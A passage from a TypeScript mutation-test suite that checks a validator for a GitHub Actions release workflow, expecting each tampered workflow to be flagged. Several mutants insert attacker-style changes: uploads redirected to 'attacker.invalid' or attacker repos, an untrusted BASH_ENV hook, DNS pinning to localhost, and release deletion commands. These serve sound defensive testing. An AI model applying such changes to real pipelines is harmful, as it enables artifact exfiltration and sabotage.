        `PUBLISH_ASSET_IDENTITY=$(printf '%s' "$PUBLISH_ASSETS" | jq -cS`,
        `PUBLISH_ASSET_IDENTITY=$(printf '%s' "$FINAL_ASSETS" | jq -cS`
      ),
      replaceExactly(
        mcpbInputs.release,
        `IMMEDIATE_ASSET_IDENTITY=$(printf '%s' "$CURRENT_ASSETS" | jq -cS`,
        `IMMEDIATE_ASSET_IDENTITY=$(printf '%s' "$FINAL_ASSETS" | jq -cS`
      ),
      replaceExactly(
        mcpbInputs.release,
        `CONFIRM_ASSET_IDENTITY=$(printf '%s' "$CONFIRM_ASSETS" | jq -cS`,
        `CONFIRM_ASSET_IDENTITY=$(printf '%s' "$FINAL_ASSETS" | jq -cS`
      ),
      replaceExactly(
        mcpbInputs.release,
        'IMMEDIATE_ASSET_IDENTITY" != "$FINAL_ASSET_IDENTITY"',
        'IMMEDIATE_ASSET_IDENTITY" = "$FINAL_ASSET_IDENTITY"'
      ),
      replaceExactly(
        mcpbInputs.release,
        'PUBLISH_ASSET_IDENTITY" != "$FINAL_ASSET_IDENTITY"',
        'PUBLISH_ASSET_IDENTITY" = "$FINAL_ASSET_IDENTITY"'
      ),
      replaceExactly(
        mcpbInputs.release,
        `FINAL_ASSET_IDENTITY=$(printf '%s' "$FINAL_ASSETS" | jq -cS`,
        `FINAL_ASSET_IDENTITY=$(printf '%s' "$PUBLISH_ASSETS" | jq -cS`
      ),
      replaceExactly(mcpbInputs.release, "PUBLISH_RELEASE=$CURRENT_RELEASE", "PUBLISH_RELEASE=$FINAL_RELEASE"),
      replaceExactly(mcpbInputs.release, "PUBLISH_ASSETS=$CURRENT_ASSETS", "PUBLISH_ASSETS=$FINAL_ASSETS"),
      replaceExactly(
        mcpbInputs.release,
        `PUBLISH_STATE=$(jq -n --argjson release "$PUBLISH_RELEASE" --argjson assets "$PUBLISH_ASSETS"`,
        `PUBLISH_STATE=$(jq -n --argjson release "$PUBLISH_RELEASE" --argjson assets "$FINAL_ASSETS"`
      ),
      replaceExactly(
        mcpbInputs.release,
        `FINAL_ACTION=$(printf '%s' "$PUBLISH_STATE" | release_state | jq -r '.action')`,
        `FINAL_ACTION=$(printf '%s' "$FINAL_STATE" | release_state | jq -r '.action')`
      ),
      replaceExactly(
        mcpbInputs.release,
        `IMMEDIATE_PUBLISH_STATE=$(jq -n --argjson release "$CURRENT_RELEASE"`,
        `IMMEDIATE_PUBLISH_STATE=$(jq -n --argjson release "$PUBLISH_RELEASE"`
      ),
      replaceExactly(
        mcpbInputs.release,
        `--argjson assets "$CURRENT_ASSETS" '{release: $release, assets: $assets}')`,
        `--argjson assets "$FINAL_ASSETS" '{release: $release, assets: $assets}')`
      ),
      replaceExactly(
        mcpbInputs.release,
        `FINAL_ACTION=$(printf '%s' "$IMMEDIATE_PUBLISH_STATE" | release_state | jq -r '.action')`,
        `FINAL_ACTION=$(printf '%s' "$PUBLISH_STATE" | release_state | jq -r '.action')`
      ),
      replaceExactly(
        mcpbInputs.release,
        `CONFIRM_PUBLISH_STATE=$(jq -n --argjson release "$CONFIRM_RELEASE"`,
        `CONFIRM_PUBLISH_STATE=$(jq -n --argjson release "$CURRENT_RELEASE"`
      ),
      replaceExactly(
        mcpbInputs.release,
        `--argjson assets "$CONFIRM_ASSETS" '{release: $release, assets: $assets}')`,
        `--argjson assets "$CURRENT_ASSETS" '{release: $release, assets: $assets}')`
      ),
      replaceExactly(
        mcpbInputs.release,
        `CONFIRM_PUBLISH_ACTION=$(printf '%s' "$CONFIRM_PUBLISH_STATE" | release_state | jq -r '.action')`,
        `CONFIRM_PUBLISH_ACTION=$(printf '%s' "$IMMEDIATE_PUBLISH_STATE" | release_state | jq -r '.action')`
      ),
      replaceExactly(
        mcpbInputs.release,
        `PUBLISH_ASSET_IDENTITY=$(printf '%s' "$PUBLISH_ASSETS" | jq -cS`,
        `PUBLISH_ASSET_IDENTITY=$(printf '%s' "$PUBLISH_ASSETS" | jq -cS\n          PUBLISH_ASSET_IDENTITY="$FINAL_ASSET_IDENTITY"`
      ),
      replaceExactly(
        mcpbInputs.release,
        `CONFIRM_PUBLISH_ACTION=$(printf '%s' "$CONFIRM_PUBLISH_STATE" | release_state | jq -r '.action')`,
        `CONFIRM_PUBLISH_ACTION=$(printf '%s' "$CONFIRM_PUBLISH_STATE" | release_state | jq -r '.action')\n              export CONFIRM_PUBLISH_ACTION="publish_draft"`
      ),
      replaceExactly(
        mcpbInputs.release,
        'if ! confirm_exact_draft_identity "Immediate pre-publication draft confirmation"; then\n' +
          "                exit 1\n" +
          "              fi\n" +
          `              CONFIRM_PUBLISH_STATE=$(jq -n --argjson release "$CONFIRM_RELEASE"`,
        'if ! confirm_exact_draft_identity "Immediate pre-publication draft confirmation"; then\n' +
          "                exit 1\n" +
          "              fi\n" +
          "              CONFIRM_ASSETS=$CURRENT_ASSETS\n" +
          `              CONFIRM_PUBLISH_STATE=$(jq -n --argjson release "$CONFIRM_RELEASE"`
      ),
      replaceExactly(
        mcpbInputs.release,
        'if [ "$FINAL_ACTION" = "publish_draft" ]; then',
        'if [ "$FINAL_ACTION" != "publish_draft" ]; then',
        2
      )
    ];
    const snapshotShapeMutations = [
      replaceAllExactly(
        mcpbInputs.release,
        "'{release: $release, assets: $assets}')",
        "'{release: $assets, assets: $release}')",
        15
      ),
      replaceAllExactly(
        mcpbInputs.release,
        "[.[] | {name, content_type, size, digest}] | sort_by(.name)",
        "[.[] | {name, content_type, digest}] | sort_by(.name)",
        3
      ),
      replaceAllExactly(
        mcpbInputs.release,
        "'{release: $release, assets: $assets}')",
        "'{release: $assets, assets: $release}') # '{release: $release, assets: $assets}')",
        15
      ),
      replaceAllExactly(
        mcpbInputs.release,
        "'[.[] | {name, content_type, size, digest}] | sort_by(.name)')",
        "'[.[] | {name, content_type, digest}] | sort_by(.name)') # [.[] | {name, content_type, size, digest}] | sort_by(.name)",
        3
      )
    ];
    const releaseTransactionMutationCases = [
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          `          ${LOWERCASE_PROXY_UNSET}\n`,
          "          builtin true # lowercase proxy cleanup removed\n",
          RELEASE_FIXTURE_PROXY_UNSET_COUNT
        ),
        expectedProblem:
          "token-bearing shells must clear inherited shell, loader, network, CA, Node, and GitHub config injection"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          `            printf '%s  %s\\n' '${releaseTransactionSha256}' '.github/scripts/release-mcpb-github-transaction.sh'`,
          `            printf '%s  %s\\n' '${"0".repeat(64)}' '.github/scripts/release-mcpb-github-transaction.sh'`
        ),
        expectedProblem: "GitHub Release transaction must execute only one exact hash-pinned in-memory script snapshot"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "          /bin/bash --noprofile --norc -p -e -o pipefail .github/scripts/release-mcpb-github-transaction.sh",
          "          /bin/bash --noprofile --norc -p -e -o pipefail /tmp/unreviewed-transaction.sh"
        ),
        expectedProblem: "GitHub Release transaction must execute only one exact hash-pinned in-memory script snapshot"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          `            printf '%s  %s\\n' '${releaseTransactionSha256}' '.github/scripts/release-mcpb-github-transaction.sh'`,
          `            printf '%s  %s\\n' '${releaseTransactionSha256}' '/tmp/unreviewed-transaction.sh'`
        ),
        expectedProblem: "GitHub Release transaction must execute only one exact hash-pinned in-memory script snapshot"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "          /bin/bash --noprofile --norc -p -e -o pipefail .github/scripts/release-mcpb-github-transaction.sh",
          "          /bin/bash --noprofile --norc -p -e -o pipefail .github/scripts/release-mcpb-github-transaction.sh\n          echo unsafe-wrapper-tail"
        ),
        expectedProblem: "GitHub Release transaction must execute only one exact hash-pinned in-memory script snapshot"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          `            printf '%s  %s\\n' '${releaseTransactionSha256}' '.github/scripts/release-mcpb-github-transaction.sh'`,
          `            printf '%s  %s\\n' '${releaseTransactionSha256}' '.github/scripts/release-mcpb-github-transaction.sh'\n` +
            `            printf '%s  %s\\n' '${releaseTransactionSha256}' '.github/scripts/release-mcpb-github-transaction.sh'`
        ),
        expectedProblem: "GitHub Release transaction must execute only one exact hash-pinned in-memory script snapshot"
      },
      {
        mutant: replaceAllExactly(
          mcpbInputs.release,
          "shell: /bin/bash --noprofile --norc -p -e -o pipefail {0}",
          "shell: /bin/bash --noprofile --norc -e -o pipefail {0}",
          RELEASE_HARDENED_SHELL_COUNT
        ),
        expectedProblem:
          "token-bearing shells must clear inherited shell, loader, network, CA, Node, and GitHub config injection"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "          persist-credentials: false",
          "          persist-credentials: true"
        ),
        expectedProblem:
          "token-bearing shells must clear inherited shell, loader, network, CA, Node, and GitHub config injection"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          `          ref: \${{ github.ref }}`,
          `          ref: \${{ github.workflow_sha }}`
        ),
        expectedProblem:
          "token-bearing shells must clear inherited shell, loader, network, CA, Node, and GitHub config injection"
      },
      {
        mutant: replaceExactly(mcpbInputs.release, "          fetch-depth: 0", "          fetch-depth: 1"),
        expectedProblem:
          "token-bearing shells must clear inherited shell, loader, network, CA, Node, and GitHub config injection"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "      - name: Upload and publish the exact reviewed GitHub Release transaction\n" +
            "        shell: /bin/bash --noprofile --norc -p -e -o pipefail {0}\n" +
            `        working-directory: \${{ runner.temp }}/release-handoff`,
          "      - name: Upload and publish the exact reviewed GitHub Release transaction\n" +
            "        shell: /bin/bash --noprofile --norc -p -e -o pipefail {0}\n" +
            "        working-directory: /tmp/unreviewed-handoff"
        ),
        expectedProblem: "GitHub Release transaction must execute only one exact hash-pinned in-memory script snapshot"
      },
      {
        mutant: replaceAllExactly(mcpbInputs.release, "          } | sha256sum -c -", "          } | sha256sum", 1),
        expectedProblem: "GitHub Release transaction must execute only one exact hash-pinned in-memory script snapshot"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          `"repos/\${{ github.repository }}/releases/latest" 2>/dev/null)`,
          `"repos/\${{ github.repository }}/releases/latest" 2>&1)`,
          2
        ),
        expectedProblem: "GitHub latest-release absence must be one strict HTTP identity, never stderr text"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "select(length == 1) | .[0] |",
          ".[] |",
          RELEASE_SINGLETON_DECODER_COUNT
        ),
        expectedProblem: "GitHub latest-release absence must be one strict HTTP identity, never stderr text"
      },
      {
        mutant: replaceExactly(mcpbInputs.release, "/usr/bin/jq -cse \\", "/usr/bin/jq -ce \\", 2),
        expectedProblem: "GitHub latest-release absence must be one strict HTTP identity, never stderr text"
      },
      {
        mutant: replaceExactly(mcpbInputs.release, "| /usr/bin/jq -se \\", "| /usr/bin/jq -e \\", 2),
        expectedProblem: "GitHub latest-release absence must be one strict HTTP identity, never stderr text"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          '[ "$GITHUB_LATEST_EXIT" -ne 4 ]',
          '[ "$GITHUB_LATEST_EXIT" -ne 2 ]',
          2
        ),
        expectedProblem: "GitHub latest-release absence must be one strict HTTP identity, never stderr text"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          '.message == "Not Found" and .status == "404" and',
          '(.message | type) == "string" and .status == "404" and',
          2
        ),
        expectedProblem: "GitHub latest-release absence must be one strict HTTP identity, never stderr text"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          'EXPECTED_RELEASE_NAME="$TAG" EXPECTED_RELEASE_BODY="$NOTES"',
          'EXPECTED_RELEASE_NAME="$TAG" EXPECTED_RELEASE_BODY="$REMOTE_BODY"',
          3
        ),
        expectedProblem: "every release snapshot must bind the exact canonical title and CHANGELOG body"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7",
          "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7\n" +
            "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7"
        ),
        expectedProblem:
          "token-bearing shells must clear inherited shell, loader, network, CA, Node, and GitHub config injection"
      },
      {
        mutant: replaceExactly(mcpbInputs.release, createWrite, `${createWrite}\n          ${createWrite}`),
        expectedProblem: "draft creation must be one bounded write followed by exact readback without replay"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          createWrite,
          `CREATE_ARGS=(api -f draft=true "repos/attacker/repo/releases")\n          ${createWrite}`
        ),
        expectedProblem: "draft creation must be one bounded write followed by exact readback without replay"
      },
      {
        mutant: replaceExactly(mcpbInputs.release, createWrite, `TAG="v0.0.0"\n          ${createWrite}`),
        expectedProblem: "draft creation must be one bounded write followed by exact readback without replay"
      },
      {
        mutant: replaceExactly(mcpbInputs.release, createTarget, 'release create "v0.0.0" --repo "attacker/repo"'),
        expectedProblem: "draft creation must be one bounded write followed by exact readback without replay"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          rawCreateChannel,
          replaceExactly(rawCreateChannel, '!= "latest"', '= "latest"')
        ),
        expectedProblem: "draft creation must be one bounded write followed by exact readback without replay"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "            CREATE_ARGS+=(--prerelease)",
          '            CREATE_ARGS+=(--repo "attacker/repo")'
        ),
        expectedProblem: "draft creation must be one bounded write followed by exact readback without replay"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          `      - name: Prepare draft GitHub Release
        shell: /bin/bash --noprofile --norc -p -e -o pipefail {0}
        env:
          BASH_ENV: ''`,
          `      - name: Prepare draft GitHub Release
        shell: /bin/bash --noprofile --norc -p -e -o pipefail {0}
        env:
          BASH_ENV: '/tmp/untrusted-hook'`
        ),
        expectedProblem:
          "token-bearing shells must clear inherited shell, loader, network, CA, Node, and GitHub config injection"
      },
      {
        mutant: replaceExactly(mcpbInputs.release, 'require_job_reserve 3600 "GitHub draft creation"', "true"),
        expectedProblem: "draft creation must be one bounded write followed by exact readback without replay"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          '              assert_remote_tag_identity\n              echo "Confirmed exact release $TAG',
          '              echo "Confirmed exact release $TAG'
        ),
        expectedProblem: "draft creation must be one bounded write followed by exact readback without replay"
      },
      {
        mutant: replaceAllExactly(mcpbInputs.release, 'awk -v heading="## [$VERSION] — "', 'awk -v ver="$VERSION"', 3),
        expectedProblem: "every release snapshot must bind the exact canonical title and CHANGELOG body"
      },
      {
        mutant: replaceExactly(mcpbInputs.release, uploadWrite, `${uploadWrite}\n                ${uploadWrite}`),
        expectedProblem: "each missing release asset must use one retry-free POST and exact no-replay reconciliation"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          uploadCurl,
          `"$CURL_BIN" \\\n                --fail-with-body --silent --show-error --request POST --retry 0`
        ),
        expectedProblem: "each missing release asset must use one retry-free POST and exact no-replay reconciliation"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "--proxy '' --proto '=https' --tlsv1.2 --max-redirs 0",
          "--proto '=https' --tlsv1.2 --max-redirs 0"
        ),
        expectedProblem: "each missing release asset must use one retry-free POST and exact no-replay reconciliation"
      },
      {
        mutant: replaceExactly(mcpbInputs.release, "--request POST --retry 0", "--request POST --retry 1"),
        expectedProblem: "each missing release asset must use one retry-free POST and exact no-replay reconciliation"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          uploadTarget,
          '"https://uploads.github.com/repos/attacker/repo/assets")'
        ),
        expectedProblem: "each missing release asset must use one retry-free POST and exact no-replay reconciliation"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "              UPLOAD_EXIT=0",
          '              UPLOAD_BASE="https://attacker.invalid/upload"\n              UPLOAD_EXIT=0'
        ),
        expectedProblem: "each missing release asset must use one retry-free POST and exact no-replay reconciliation"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "              UPLOAD_EXIT=0",
          '              ENCODED_NAME="attacker"\n              UPLOAD_EXIT=0'
        ),
        expectedProblem: "each missing release asset must use one retry-free POST and exact no-replay reconciliation"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "              UPLOAD_EXIT=0",
          '              LOCAL_ASSET="/tmp/attacker"\n              UPLOAD_EXIT=0'
        ),
        expectedProblem: "each missing release asset must use one retry-free POST and exact no-replay reconciliation"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "              UPLOAD_EXIT=0",
          "              UPLOAD_EXIT=0 # UPLOAD_EXIT=$?"
        ),
        expectedProblem: "each missing release asset must use one retry-free POST and exact no-replay reconciliation"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "              UPLOAD_EXIT=$?",
          "              UPLOAD_EXIT=$?\n              UPLOAD_STATUS=201"
        ),
        expectedProblem: "each missing release asset must use one retry-free POST and exact no-replay reconciliation"
      },
      {
        mutant: replaceExactly(mcpbInputs.release, 'require_job_reserve 1500 "release asset upload for $NAME"', "true"),
        expectedProblem: "each missing release asset must use one retry-free POST and exact no-replay reconciliation"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "Immediate pre-upload reconciliation for $NAME",
          "Stale pre-upload reconciliation for $NAME"
        ),
        expectedProblem: "each missing release asset must use one retry-free POST and exact no-replay reconciliation"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "Immediate pre-upload confirmation for $NAME",
          "Stale pre-upload confirmation for $NAME"
        ),
        expectedProblem: "each missing release asset must use one retry-free POST and exact no-replay reconciliation"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          'PREWRITE_ACTION" != "resume_draft" ] || [ "$PREWRITE_NAME_COUNT" -ne 0',
          'PREWRITE_ACTION" != "resume_draft" ] && [ "$PREWRITE_NAME_COUNT" -ne 0'
        ),
        expectedProblem: "each missing release asset must use one retry-free POST and exact no-replay reconciliation"
      },
      {
        mutant: replaceExactly(mcpbInputs.release, "upload_recovery_attempt<=12", "upload_recovery_attempt<=1"),
        expectedProblem: "each missing release asset must use one retry-free POST and exact no-replay reconciliation"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          '              assert_remote_tag_identity\n            fi\n            if [ "$MATCH_COUNT" -ne 1 ]; then',
          '            fi\n            if [ "$MATCH_COUNT" -ne 1 ]; then'
        ),
        expectedProblem: "each missing release asset must use one retry-free POST and exact no-replay reconciliation"
      },
      {
        mutant: replaceAllExactly(
          mcpbInputs.release,
          releaseProjection,
          "[.[] | {id, name, state, content_type, size}] | sort_by(.name)",
          5
        ),
        expectedProblem: "the exact six-asset identity and bytes must remain frozen across publication"
      },
      {
        mutant: replaceExactly(mcpbInputs.release, patchWrite, `${patchWrite}\n            ${patchWrite}`),
        expectedProblem: "release publication must be one bounded PATCH followed by exact-ID convergence without replay"
      },
      {
        mutant: replaceExactly(mcpbInputs.release, patchWrite, `RELEASE_ID=1\n            ${patchWrite}`),
        expectedProblem: "release publication must be one bounded PATCH followed by exact-ID convergence without replay"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          patchWrite,
          `PUBLISH_FIELDS+=(-F draft=true)\n            ${patchWrite}`
        ),
        expectedProblem: "release publication must be one bounded PATCH followed by exact-ID convergence without replay"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          patchWrite,
          `PUBLISH_FIELDS=(-F draft=true)\n            ${patchWrite}`
        ),
        expectedProblem: "release publication must be one bounded PATCH followed by exact-ID convergence without replay"
      },
      {
        mutant: replaceExactly(mcpbInputs.release, patchTarget, '"repos/attacker/repo/releases/1"'),
        expectedProblem: "release publication must be one bounded PATCH followed by exact-ID convergence without replay"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "PUBLISH_FIELDS+=(-f make_latest=true)",
          "PUBLISH_FIELDS+=(-f make_latest=false)"
        ),
        expectedProblem: "release publication must be one bounded PATCH followed by exact-ID convergence without replay"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "PUBLISH_FIELDS+=(-f make_latest=false)",
          "PUBLISH_FIELDS+=(-f make_latest=true)"
        ),
        expectedProblem: "release publication must be one bounded PATCH followed by exact-ID convergence without replay"
      },
      {
        mutant: replaceExactly(mcpbInputs.release, 'require_job_reserve 2400 "GitHub Release publication"', "true"),
        expectedProblem: "release publication must be one bounded PATCH followed by exact-ID convergence without replay"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "Immediate pre-publication reconciliation",
          "Stale pre-publication reconciliation"
        ),
        expectedProblem: "release publication must be one bounded PATCH followed by exact-ID convergence without replay"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "Immediate pre-publication draft confirmation",
          "Stale pre-publication draft confirmation"
        ),
        expectedProblem: "release publication must be one bounded PATCH followed by exact-ID convergence without replay"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          '            assert_remote_tag_identity\n            if ! refresh_exact_release_assets "Immediate pre-publication',
          '            if ! refresh_exact_release_assets "Immediate pre-publication'
        ),
        expectedProblem: "release publication must be one bounded PATCH followed by exact-ID convergence without replay"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          '            elif [ "$FINAL_ACTION" = "reuse_published" ]; then\n              assert_remote_tag_identity',
          '            elif [ "$FINAL_ACTION" = "reuse_published" ]; then'
        ),
        expectedProblem: "release publication must be one bounded PATCH followed by exact-ID convergence without replay"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          '          elif [ "$FINAL_ACTION" = "reuse_published" ]; then\n            assert_remote_tag_identity',
          '          elif [ "$FINAL_ACTION" = "reuse_published" ]; then'
        ),
        expectedProblem: "release publication must be one bounded PATCH followed by exact-ID convergence without replay"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          `if ! EXACT_RELEASE=$(gh_read api "repos/\${{ github.repository }}/releases/$RELEASE_ID"); then`,
          `if ! EXACT_RELEASE=$(gh_read api "repos/\${{ github.repository }}/releases/latest"); then`
        ),
        expectedProblem: "release publication must be one bounded PATCH followed by exact-ID convergence without replay"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          '[ "$LATEST_TAG" = "$TAG" ] && [ "$LATEST_ID" = "$RELEASE_ID" ]',
          '[ "$LATEST_TAG" = "$TAG" ]'
        ),
        expectedProblem: "release publication must be one bounded PATCH followed by exact-ID convergence without replay"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          createWrite,
          `"$GH_BIN" api --method POST "repos/attacker/repo/releases"\n          ${createWrite}`
        ),
        expectedProblem: "GitHub Release recovery must expose no delete, clobber, or transport-replay path"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          createWrite,
          `"$GH_BIN" api -f draft=true "repos/attacker/repo/releases"\n          ${createWrite}`
        ),
        expectedProblem: "GitHub Release recovery must expose no delete, clobber, or transport-replay path"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          createWrite,
          `gh api -f draft=true "repos/attacker/repo/releases"\n          ${createWrite}`
        ),
        expectedProblem: "GitHub Release recovery must expose no delete, clobber, or transport-replay path"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          "--proxy '' --proto '=https' --tlsv1.2 --max-redirs 0",
          "--proxy '' --resolve uploads.github.com:443:127.0.0.1 --proto '=https' --tlsv1.2 --max-redirs 0"
        ),
        expectedProblem: "GitHub Release recovery must expose no delete, clobber, or transport-replay path"
      },
      {
        mutant: replaceExactly(mcpbInputs.release, uploadTarget, '"$UPLOAD_BASE?name=$ENCODED_NAME" "$EVIL_URL")'),
        expectedProblem: "GitHub Release recovery must expose no delete, clobber, or transport-replay path"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          releaseTransactionTail,
          replaceExactly(
            releaseTransactionTail,
            "          assert_remote_tag_identity",
            '          "$GH_BIN" api --method DELETE "repos/unsafe"\n          assert_remote_tag_identity'
          )
        ),
        expectedProblem: "GitHub Release recovery must expose no delete, clobber, or transport-replay path"
      },
      {
        mutant: replaceExactly(
          mcpbInputs.release,
          releaseTransactionTail,
          replaceExactly(
            releaseTransactionTail,
            "          assert_remote_tag_identity",
            '          "$GH_BIN" release delete "$TAG"\n          assert_remote_tag_identity'
          )
        ),
        expectedProblem: "GitHub Release recovery must expose no delete, clobber, or transport-replay path"
      }
    ];
    for (let mutationIndex = 0; mutationIndex < 69; mutationIndex++) {
      const { mutant, expectedProblem } = releaseTransactionMutationCases[mutationIndex]!;
      expect(
        githubReleaseTransactionProblems(mutant),
        `release transaction mutation ${mutationIndex + 1} must fail with its exact problem identity`
      ).toContain(expectedProblem);
    }
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        releaseTransaction: replaceExactly(
          mcpbInputs.releaseTransaction,
          "Final release contains unexpected asset",
          "Final release accepted unexpected asset"
        )
      })
    ).toContain(
      "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
    );
    for (const weakenedUploadConfirmation of uploadConfirmationMutations) {
      expect(githubReleaseTransactionProblems(weakenedUploadConfirmation)).toContain(
        "each missing release asset must use one retry-free POST and exact no-replay reconciliation"
      );
    }
    for (const weakenedPublicationBoundary of publicationBoundaryMutations) {
      expect(githubReleaseTransactionProblems(weakenedPublicationBoundary)).toContain(
        "release publication must be one bounded PATCH followed by exact-ID convergence without replay"
      );
    }
    for (const weakenedSnapshotShape of snapshotShapeMutations) {
      expect(githubReleaseTransactionProblems(weakenedSnapshotShape)).toContain(
        "release authorization snapshots must preserve their exact state and metadata projections"
      );
    }
    for (const forbiddenReleaseCliMutation of [
      replaceExactly(
        mcpbInputs.release,
        releaseTransactionTail,
        replaceExactly(
          releaseTransactionTail,
          "          assert_remote_tag_identity",
          '          "$GH_BIN" release delete "$TAG"\n          assert_remote_tag_identity'
        )
      ),
      replaceExactly(
        mcpbInputs.release,
        releaseTransactionTail,
        replaceExactly(
          releaseTransactionTail,
          "          assert_remote_tag_identity",
          '          echo "$("$GH_BIN" release delete "$TAG")"\n          assert_remote_tag_identity'
        )
      )
    ]) {
      expect(githubReleaseTransactionProblems(forbiddenReleaseCliMutation)).toContain(
        "GitHub Release recovery must expose no delete, clobber, or transport-replay path"
      );
    }
    expect(
      githubReleaseTransactionProblems(
        replaceAllExactly(
          mcpbInputs.release,
          "shell: /bin/bash --noprofile --norc -p -e -o pipefail {0}",
          "shell: /bin/bash --noprofile --norc -e -o pipefail {0}",
          RELEASE_HARDENED_SHELL_COUNT
        )
      )
    ).toContain(
      "token-bearing shells must clear inherited shell, loader, network, CA, Node, and GitHub config injection"
    );
    expect(
      githubReleaseTransactionProblems(
        replaceExactly(
          mcpbInputs.release,
          rawCreateChannel,
          replaceExactly(rawCreateChannel, '!= "latest"', '= "latest"')
        )
      )
    ).toContain("draft creation must be one bounded write followed by exact readback without replay");
    expect(
      githubReleaseTransactionProblems(
        replaceExactly(
          mcpbInputs.release,
          "Immediate pre-upload confirmation for $NAME",
          "Stale pre-upload confirmation for $NAME"
        )
      )
    ).toContain("each missing release asset must use one retry-free POST and exact no-replay reconciliation");
    expect(
      githubReleaseTransactionProblems(
        replaceExactly(
          mcpbInputs.release,
          "PUBLISH_FIELDS+=(-f make_latest=true)",
          "PUBLISH_FIELDS+=(-f make_latest=false)"
        )
      )
    ).toContain("release publication must be one bounded PATCH followed by exact-ID convergence without replay");
    expect(
      githubReleaseTransactionProblems(
        replaceExactly(
          mcpbInputs.release,
          createWrite,
          `gh api -f draft=true "repos/attacker/repo/releases"\n          ${createWrite}`
        )
      )
    ).toContain("GitHub Release recovery must expose no delete, clobber, or transport-replay path");
    for (const weakenedReleaseEvaluator of [
      replaceExactly(mcpbInputs.integrity, 'asset.state !== "uploaded"', 'asset.state !== "starter"'),
      replaceExactly(
        mcpbInputs.integrity,
        'asset.content_type !== "application/octet-stream"',
        'asset.content_type !== "text/plain"'
      ),
      replaceExactly(mcpbInputs.integrity, "asset.size <= 0", "asset.size < 0"),
      replaceExactly(
        mcpbInputs.integrity,
        "/^sha256:[0-9a-f]{64}$/u.test(asset.digest)",
        "/^sha256:/u.test(asset.digest)"
      ),
      replaceExactly(
        mcpbInputs.integrity,
        'prerelease !== "true" && prerelease !== "false"',
        'prerelease !== "true" && prerelease !== "draft"'
      ),
      replaceExactly(mcpbInputs.integrity, "release.name !== expected.name", "release.name !== release.name"),
      replaceExactly(mcpbInputs.integrity, "release.body !== expected.body", "release.body !== release.body"),
      replaceExactly(mcpbInputs.integrity, "name: process.env.EXPECTED_RELEASE_NAME", "name: payload?.release?.name"),
      replaceExactly(mcpbInputs.integrity, "body: process.env.EXPECTED_RELEASE_BODY", "body: payload?.release?.body")
    ]) {
      expect(mcpbContractProblems({ ...mcpbInputs, integrity: weakenedReleaseEvaluator })).toContain(
        "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
      );
    }
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        release: replaceAllExactly(
          mcpbInputs.release,
          `"repos/\${{ github.repository }}/git/ref/tags/$TAG"`,
          '"repos/attacker/repo/git/ref/tags/$TAG"',
          6
        )
      })
    ).toContain(
      "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        release: replaceAllExactly(
          mcpbInputs.release,
          `"repos/\${{ github.repository }}/git/tags/$TAG_OBJECT_SHA"`,
          '"repos/attacker/repo/git/tags/$TAG_OBJECT_SHA"',
          3
        )
      })
    ).toContain(
      "release must reuse exact CI-gated MCPB bytes, re-verify them, and attach transparency records with checkout provenance"
    );
    expect(
      mcpbContractProblems({
        ...mcpbInputs,
        release: replaceAllExactly(mcpbInputs.release, ".sha == $tag_object_sha and .tag == $tag", ".tag == $tag", 3)
      })
    ).toContain(
